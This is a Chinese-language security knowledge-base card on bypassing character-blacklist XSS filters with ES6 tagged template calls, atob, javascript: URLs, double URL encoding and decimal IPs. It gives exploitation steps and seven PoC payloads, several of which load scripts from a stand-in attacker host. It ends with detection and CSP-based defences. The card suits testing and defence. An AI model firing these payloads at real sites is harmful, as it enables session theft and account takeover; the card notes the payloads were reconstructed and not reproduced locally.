---
id: web-generic-xss-tagged-template-blacklist-bypass
title: 极端字符黑名单 XSS：ES6 标签模板调用（tagged template）替代圆括号与点号，串联 atob/伪协议/十进制 IP 执行
type: scenario
domain: web
path: web/generic/xss
technique: xss-tagged-template-call-parenthesis-dot-blacklist-bypass
aliases:
- 标签模板 XSS
- tagged template 绕过括号过滤
- setTimeout 反引号 XSS
- Function 反引号 atob
- 无括号 XSS
- 无点号 XSS 伪协议
- 十进制 IP XSS
- 独孤九剑 XSS
tags:
- xss
- filter-bypass
- javascript
- template-literal
- tagged-template
- atob
- javascript-protocol
- dom
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V775
  verified_at: '2026-11-14T18:03:48+08:00'
  notes: '已对照原文核对（0图）：标签模板调用替代 ()、setTimeout/Function/atob/location.replace/open 载体、SVG script HTML 实体编码、%252e 双重编码、十进制 IP 与原文各关思路逐条一致；原文 payload 为转载排版含空格/折行错位，卡内已注明按标签模板语义重构等价形式。修正两处错误：1) 十进制 IP 换算 2067398186 实为 123.57.254.42（原写 123.56.78.90，原理与 PoC 各一处）；2) 『JS 字符串内还可用 ev... 编码』乱码补全为 \u 转义示例。查重：与 throw-onerror、template-literal、scriptless、encoding-obfuscation、ip-notation 等仅 related，非同链，保留。未验证点：原文无截图且部分 payload 断行，未本地复现；现代浏览器对 data:text/html iframe 与窗口名 javascript: 有限制。'
---

## 一句话结论

当反射点位于 HTML/JS 上下文且过滤了 `()`、`.`、`#`、`\`、`%`、`<>`、引号、方括号、花括号等一长串字符时，可以用 ES6 标签模板（tagged template）调用 `func`...`` 代替 `func(...)`：模板对象会作为第一个实参传给函数，因此 `setTimeout`payload``、`Function`payload``、`location.replace`javascript:...``、`open`javascript:name//${...}`` 等写法在完全不出现圆括号的情况下即可执行代码；配合 `atob` 解码 base64、`String.fromCharCode` 构造被过滤字符、URL/双重 URL 编码绕过点号、十进制 IP 替代点分 IP、SVG script 内的 HTML 实体编码，可在逐级收紧的黑名单下稳定构造 XSS。

## 原理

- **标签模板本身的语义**：`tag`abc${x}def`` 等价于调用 `tag(templateObject, x)`，其中 `templateObject` 是包含字符串片段（及 `raw` 属性）的数组。攻击者不需要任何圆括号就能把「字符串/数组」作为实参传给任意可访问函数——这是绕过 `()` 过滤的核心。
- **对接受字符串的函数即执行原语**：
  - `setTimeout`code``：定时器把模板对象转成字符串后作为代码求值（模板数组的 toString 为片段拼接），等价 `setTimeout('code')`，无需括号。
  - `Function`body${atob`base64payload`}``：`Function` 构造函数把模板对象/插值字符串拼接成函数体并返回新函数；`atob` 也是标签调用，把 base64 还原为真实代码。如果环境过滤 `Function` 关键字，可用 `top["constructor"]["constructor"]`（方括号访问规避点号）或 `setTimeout` 替代。
  - `location.replace`javascript:...``、`frames[0]["location"]["replace"]`data:text/html;base64,...``：标签调用传入 URL；`javascript:` 伪协议直接执行，`data:text/html;base64` 交给 iframe 渲染。
  - `open`javascript:name//${atob`...`}``：`window.open(url, target)` 的第二个参数（窗口名）同样作为 `javascript:` URL 执行；标签调用下第一个实参为模板对象、第二个为插值，正好落到 `open(url, name)` 两个位置。
- **点号过滤绕过**：属性访问改用方括号字符串：`top["document"]["write"]`、`location["hash"]["slice"]`；URL 中的点号可用 `%2e`（一次 URL 解码后还原）或 `%252e`（服务端解码一层后剩 `%2e`，浏览器解析 URL 时再解码一次），使过滤层看到的字符串不含 `.`；主机名可用十进制整数形式（如 `2067398186` 等价 `123.57.254.42`），不出现点。
- **等号/括号/尖括号过滤绕过**：`=`、`(`、`)`、`<`、`>` 可用 `String.fromCharCode` 通过标签调用生成（`top["String"]["fromCharCode"]`60` 得到 `<`），或在 SVG 的 `<script>` 内使用 HTML 实体编码（`&#x65;` 等）书写 `alert(...)`，利用 HTML 解析器先处理实体；JS 字符串内还可用 `\u` 转义编码函数名与被过滤字符（如 `\u0065\u0076\u0061\u006c\u0028\u0029` 即 `eval()`）。
- **为什么逐级可行**：每一关只增加一两个被过滤字符，前面各关的构造仍可用；攻击者按「当前可用字符集」选择载体：有 `=` 无点号→URL 编码/十进制 IP；无 `()`→标签模板/`throw onerror`；无引号/方括号→`atob`+伪协议；无 `{}`→`javascript:` 伪协议；无 `Function`→`open`/`setTimeout`。
- **前提**：反射点可控且按 HTML/JS 上下文注入；无 CSP 禁止内联脚本与 `javascript:`/`data:` URL。

## 触发条件

- 参数反射进 HTML 或 JS 上下文（引号可闭合/可注入标签）。
- 服务端黑名单逐字符过滤（如 `= ( ) . # \ % < > ' " [ ] { } Function` 等），但未做上下文感知转义或 CSP。
- 浏览器允许执行内联事件/`javascript:` 伪协议/`data:` iframe（无严格 CSP）。
- 攻击者有一个可被目标加载的外部 JS 或可用 `atob` 内联 base64 载荷。

## 利用步骤

1. 探测过滤字符集：用不同 payload 观察哪些字符被删/被拦（重点关注 `()`、`.`、`=`、引号、方括号、花括号、`<>`、`%`、`\`、`#`、`Function` 关键字）。
2. 按可用字符选择入口：能写标签则 `"><script>` 或 `"><svg><script>`（SVG script 内可写 HTML 实体编码）；只能改写 JS 上下文则用 `";"` 闭合后拼语句。
3. 构造无括号调用：`func`payload`` 标签模板；`String.fromCharCode` 生成被过滤的 `<`/`>`/`=`；`atob` 解码 base64 代码。
4. 处理点号：`top["document"]["write"]` 方括号访问；URL 中点号用 `%2e`/`%252e`；主机 IP 用十进制整数。
5. 执行/外带：`location.replace`javascript:...``、`open`javascript:name//${...}``、`data:text/html;base64` iframe，或 `with(document)body.appendChild(createElement("script")).src=...` 加载外部 alert.js。
6. 在目标浏览器验证弹窗/请求外带，按授权范围测试。

## PoC

```text
# 1) SVG script 内 HTML 实体编码绕过 =() 过滤（alert(document.hash.slice(1))）
?data="><svg><script>&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x64;&#x6f;&#x63;&#x75;&#x6d;&#x65;&#x6e;&#x74;&#x2e;&#x68;&#x61;&#x73;&#x68;&#x2e;&#x73;&#x6c;&#x69;&#x63;&#x65;&#x28;&#x31;&#x29;&#x29;</script></svg>#with(document)body.appendChild(createElement('script')).src='http://attacker/alert.js'

# 2) 无括号 SETTimeout（\u 编码字符串）：
?data=x"><script>setTimeout`eval(location.hash.slice(1))`</script>#with(document)body.appendChild(createElement('script')).src='http://attacker/alert.js'

# 3) 点号用双重 URL 编码（%252e -> 服务端解码为 %2e -> 浏览器再解码为 .）
?data=%22%3E%3Cscript%20src=http://attacker%252eexample/xss/alert%252ejs%3E%3C/script%3E

# 4) 无点号主机：十进制 IP（2067398186 == 123.57.254.42）
?data=%22%3E%3Cscript%20src=http://2067398186/xss%3E%3C/script%3E

# 5) Function + atob 标签调用（无括号、无引号，[] 可控时）
?data=Function`b${atob`ZG9jdW1lbnQud3JpdGUoIjxzY3JpcHQgc3JjPScveHNzL2FsZXJ0LmpzJz48L3NjcmlwdD4iKQ`}``

# 6) 无 {} 无 [] 时用伪协议 + atob + location 标签调用
?data=atob`ZG9jdW1lbnQud3JpdGUoIjxzY3JpcHQgc3JjPScveHNzL2FsZXJ0LmpzJz48L3NjcmlwdD4iKQ`;location[`replace`]`javascript:a`

# 7) Function 被过滤后改用 window.open 第二参数（javascript: 窗口名）
?data=open`javascript:name//${atob`PGltZyBzcmM9eCBvbmVycm9yPWFsZXJ0KDEpPg`}`
```

（原文 payload 在网络转载中存在空格/折行错位，以上为按标签模板语义重构后的等价形式；`atob` 中的 base64 为示例，实际替换为目标代码。）

## 变体与关联

- 无括号的另一种路线：`throw` 触发 `window.onerror=alert` + `toString` 覆写强制转换，见 [[web-generic-xss-javascript-url-char-filter-throw-onerror-tostring]]。
- 模板字面量跨输出点吸收中间代码（与标签调用不同），见 [[web-generic-xss-template-literal-absorbs-unclosed-quote]]。
- SVG/事件处理器/伪协议替代 script 标签的通用载体，见 [[web-generic-xss-scriptless-execution-vectors]]；字符替换/实体编码类绕过见 [[web-generic-xss-filter-bypass-encoding-obfuscation]]。
- 等价 IP 表示（十进制/十六进制/八进制）绕过字符串黑名单的通用原理，见 [[web-generic-ssrf-ip-notation-blacklist-bypass]]。
- 边界：严格 CSP（禁 inline/javascript:/data:）下全部失效；现代浏览器对 `data:text/html` iframe 与窗口名 javascript: 有限制；黑名单若改为输出编码则技巧不成立。

## 检测与防御

- 检测：请求参数中出现 `&#x`、`%252e`、十进制 IP、`setTimeout``、`Function``、`atob``、`location[`、`open`` 等特征；WAF 侧对标签模板（反引号紧跟标识符）与伪协议组合告警。
- 修复：不要用字符黑名单，改用按上下文输出编码（HTML 实体、JS 字符串转义、URL 编码）并配合 CSP；对用户输入做严格白名单。
- 加固：部署 `script-src 'self'` 等 CSP 禁内联与伪协议；对反射参数做长度/字符集限制；浏览器端开启 Trusted Types。
